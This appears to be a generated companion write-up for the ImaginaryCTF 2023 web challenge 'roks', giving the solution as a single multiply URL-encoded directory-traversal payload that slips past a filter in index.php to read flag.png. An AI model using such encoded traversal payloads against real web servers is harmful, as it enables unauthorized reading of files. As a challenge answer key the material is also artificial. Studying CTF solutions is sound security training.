# roks

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9B0D2CE7A40F344F`
> Repository: ImaginaryCTF/ImaginaryCTF-2023-Challenges
> Original path: Web/roks/README.md
> Source: https://github.com/ImaginaryCTF/ImaginaryCTF-2023-Challenges/blob/4a1b779026c3b69a71bef1c8c29eb2e9f8dbee7e/Web/roks/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** ImaginaryCTF 2023 Challenges
**Difficulty:** 

## Description

My rock enthusiast friend made a website to show off some of his pictures. Could you do something with it?

## Concept

My rock enthusiast friend made a website to show off some of his pictures. Could you do something with it?

## Objective

Reproduce the documented solution for roks and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution

## Tools

docker

## Phases

### exploitation: Solution

index.php is vulnerable to a directory transversal attack. Using url encoding to bypass the filter, we can use a payload such as %25252E%25252E%25252F%25252E%25252E%25252F%25252E%25252E%25252F%25252E%25252E%25252F%25252E%25252E%25252F%25252E%25252E%25252F%25252E%25252E%25252Fflag%25252Epng to grab the flag.

## Source

- Repository: `ImaginaryCTF/ImaginaryCTF-2023-Challenges`
- Path: `Web/roks/README.md`
- Commit: `4a1b779026c3b69a71bef1c8c29eb2e9f8dbee7e`
- URL: https://github.com/ImaginaryCTF/ImaginaryCTF-2023-Challenges/blob/4a1b779026c3b69a71bef1c8c29eb2e9f8dbee7e/Web/roks/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
